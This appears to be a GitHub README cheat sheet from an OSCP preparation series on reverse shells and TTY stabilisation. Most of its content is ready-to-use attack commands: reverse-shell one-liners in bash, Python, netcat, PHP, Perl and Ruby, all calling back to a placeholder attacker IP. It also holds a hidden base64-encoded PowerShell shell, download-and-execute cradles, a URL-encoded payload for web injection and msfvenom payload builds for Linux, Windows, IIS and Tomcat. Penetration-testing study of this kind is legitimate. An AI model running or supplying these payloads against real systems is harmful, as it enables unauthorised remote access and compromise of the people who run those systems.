<div align="center">

<img src="https://readme-typing-svg.demolab.com?font=Fira+Code&weight=700&size=24&pause=1000&color=F0A500&center=true&vCenter=true&width=700&lines=Shell+Upgrade+%26+TTY+Stabilisation;Reverse+Shell+Generation;OSCP+%7C+CTF+Essential;by+NullyBlissful" alt="Typing SVG" />

<br/>

![Shells](https://img.shields.io/badge/Topic-Reverse_Shells-E94560?style=for-the-badge)
![TTY](https://img.shields.io/badge/Topic-TTY_Upgrade-3fb950?style=for-the-badge)
![OSCP](https://img.shields.io/badge/OSCP-Day_One_Skill-orange?style=for-the-badge)

> *"A dumb shell is a dead shell. Upgrade immediately."*

</div>

---

## 🧭 Shell Upgrade Flow

```
Got reverse shell?
       │
       ▼
python3 -c 'import pty; pty.spawn("/bin/bash")'
       │
       ▼
CTRL + Z  (background it)
       │
       ▼
stty raw -echo; fg
       │
       ▼
Press Enter twice
       │
       ▼
export TERM=xterm
stty rows 38 cols 116
       │
       ▼
✅ Fully Interactive TTY
```

---

## 📋 Table of Contents

- [Reverse Shell One-Liners](#-reverse-shell-one-liners)
- [The Full TTY Upgrade](#-the-full-tty-upgrade-memorise-this)
- [Alternative Upgrade Methods](#-alternative-upgrade-methods)
- [msfvenom Payloads](#-msfvenom-payloads)
- [Windows Shells](#-windows-shells)
- [Listeners](#-listeners)

---

## 🔫 Reverse Shell One-Liners

> **Set up `nc -lvnp 4444` on Kali FIRST, then trigger on target**

### 🐧 Linux

<details>
<summary><b>Bash (most reliable)</b></summary>

```bash
bash -c 'bash -i >& /dev/tcp/KALI_IP/4444 0>&1'

# Alternative if above fails
bash -i >& /dev/tcp/KALI_IP/4444 0>&1

# URL encoded (for web injection)
bash%20-c%20%27bash%20-i%20%3E%26%20%2Fdev%2Ftcp%2FKALI_IP%2F4444%200%3E%261%27
```
</details>

<details>
<summary><b>Python3</b></summary>

```bash
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("KALI_IP",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/bash","-i"])'
```
</details>

<details>
<summary><b>Netcat</b></summary>

```bash
# With -e flag
nc -e /bin/bash KALI_IP 4444

# Without -e flag (busybox / restricted nc)
rm /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/bash -i 2>&1 | nc KALI_IP 4444 > /tmp/f
```
</details>

<details>
<summary><b>PHP</b></summary>

```bash
php -r '$sock=fsockopen("KALI_IP",4444);exec("/bin/bash -i <&3 >&3 2>&3");'
```
</details>

<details>
<summary><b>Perl</b></summary>

```bash
perl -e 'use Socket;$i="KALI_IP";$p=4444;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));connect(S,sockaddr_in($p,inet_aton($i)));open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/bash -i");'
```
</details>

<details>
<summary><b>Ruby</b></summary>

```bash
ruby -rsocket -e'f=TCPSocket.open("KALI_IP",4444).to_i;exec sprintf("/bin/bash -i <&%d >&%d 2>&%d",f,f,f)'
```
</details>

### 🪟 Windows PowerShell

<details>
<summary><b>PowerShell Encoded (most reliable)</b></summary>

```powershell
# Generate on Kali:
$cmd = '$c=New-Object Net.Sockets.TCPClient("KALI_IP",4444);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length))-ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$sb=$r+"PS "+(pwd).Path+"> ";$x=([text.encoding]::ASCII).GetBytes($sb);$s.Write($x,0,$x.Length)}'
$bytes = [System.Text.Encoding]::Unicode.GetBytes($cmd)
$encoded = [Convert]::ToBase64String($bytes)
echo "powershell -nop -w hidden -enc $encoded"

# Run on Windows target:
powershell -nop -w hidden -enc BASE64STRING_HERE
```
</details>

<details>
<summary><b>Download & Execute</b></summary>

```powershell
# Host Invoke-PowerShellTcp.ps1 on Kali
powershell -nop -c "IEX(New-Object Net.WebClient).DownloadString('http://KALI_IP/Invoke-PowerShellTcp.ps1'); Invoke-PowerShellTcp -Reverse -IPAddress KALI_IP -Port 4444"
```
</details>

---

## 🔧 The Full TTY Upgrade *(Memorise This)*

```bash
# ── Step 1: On TARGET ──────────────────────────────────
python3 -c 'import pty; pty.spawn("/bin/bash")'
# If no python3:
python -c 'import pty; pty.spawn("/bin/bash")'
# If no python:
script /dev/null -c bash

# ── Step 2: Background the shell ──────────────────────
# Press: Ctrl + Z

# ── Step 3: On KALI ───────────────────────────────────
stty raw -echo; fg

# ── Step 4: Press Enter TWICE ─────────────────────────

# ── Step 5: On TARGET ─────────────────────────────────
export TERM=xterm

# Fix terminal size (match your Kali window)
# First, on Kali (new tab): stty -a | head -1   → note rows & cols
stty rows 38 cols 116

# ✅ Done — fully interactive shell
```

---

## ⚡ Alternative Upgrade Methods

### Socat *(Perfect Shell — No Steps Needed)*

```bash
# Kali listener (instead of nc):
socat file:`tty`,raw,echo=0 TCP-LISTEN:4444

# Target (reverse shell):
socat exec:'bash -li',pty,stderr,setsid,sigint,sane TCP:KALI_IP:4444
```

### rlwrap *(Quick Win for Windows Shells)*

```bash
# Wrap nc with rlwrap for arrow keys + history
rlwrap nc -lvnp 4444
```

### Penelope *(Auto-Upgrades Shell)*

```bash
# On Kali:
python3 penelope.py 4444
# Automatically handles TTY upgrade
```

---

## 🎯 msfvenom Payloads

```bash
# ── Linux ──────────────────────────────────────────────
msfvenom -p linux/x64/shell_reverse_tcp LHOST=KALI_IP LPORT=4444 -f elf -o shell.elf
chmod +x shell.elf

# ── Windows EXE ────────────────────────────────────────
msfvenom -p windows/x64/shell_reverse_tcp LHOST=KALI_IP LPORT=4444 -f exe -o shell.exe

# ── Windows DLL ────────────────────────────────────────
msfvenom -p windows/x64/shell_reverse_tcp LHOST=KALI_IP LPORT=4444 -f dll -o shell.dll

# ── ASPX (IIS) ─────────────────────────────────────────
msfvenom -p windows/x64/shell_reverse_tcp LHOST=KALI_IP LPORT=4444 -f aspx -o shell.aspx

# ── PHP ────────────────────────────────────────────────
msfvenom -p php/reverse_php LHOST=KALI_IP LPORT=4444 -f raw -o shell.php

# ── WAR (Tomcat) ────────────────────────────────────────
msfvenom -p java/jsp_shell_reverse_tcp LHOST=KALI_IP LPORT=4444 -f war -o shell.war
```

---

## 🖥️ Windows Shells

```powershell
# Upgrade to PowerShell from cmd
powershell -nop -exec bypass

# From webshell or limited shell:
cmd.exe /c powershell -nop -exec bypass -c "IEX(iwr http://KALI_IP/shell.ps1 -UseBasicParsing)"

# Spawn new cmd (when stuck in app)
cmd.exe
start cmd.exe

# Check available languages (helps decide payload type)
where python
where python3
where perl
where node
```

---

## 📻 Listeners

| Method | Command | Best For |
|--------|---------|---------|
| Netcat | `nc -lvnp 4444` | Linux shells |
| rlwrap nc | `rlwrap nc -lvnp 4444` | Windows shells (arrow keys) |
| Socat | `socat file:\`tty\`,raw,echo=0 TCP-LISTEN:4444` | Perfect TTY |
| Penelope | `python3 penelope.py 4444` | Auto-upgrade |
| Metasploit | `use exploit/multi/handler` | Staged payloads |

---

## 🏅 Method Ranking

| Method | Quality | When to Use |
|--------|---------|-------------|
| Socat | ⭐⭐⭐⭐⭐ | When socat is on target |
| Penelope | ⭐⭐⭐⭐⭐ | General use |
| Python pty + stty | ⭐⭐⭐⭐ | Python available (almost always) |
| Script + stty | ⭐⭐⭐⭐ | Python missing |
| rlwrap | ⭐⭐⭐ | Windows/quick fix |

---

## 🔗 Related Repositories

[![Web](https://img.shields.io/badge/←_Web_Vulnerabilities-Get_Initial_Shell-E94560?style=flat-square)](https://github.com/MayanSuthar/Web-Vulnerability)
[![Escalation](https://img.shields.io/badge/→_Privilege_Escalation-After_Shell-3fb950?style=flat-square)](https://github.com/MayanSuthar/Escalation)
[![Pivoting](https://img.shields.io/badge/→_Pivoting-Internal_Network-1f6feb?style=flat-square)](https://github.com/MayanSuthar/Pivoting)

---

<div align="center">
<sub>Part of <a href="https://github.com/MayanSuthar">NullyBlissful OSCP Prep Series</a> · <a href="https://medium.com/@mayan230848">Read writeups on Medium</a></sub>
</div>
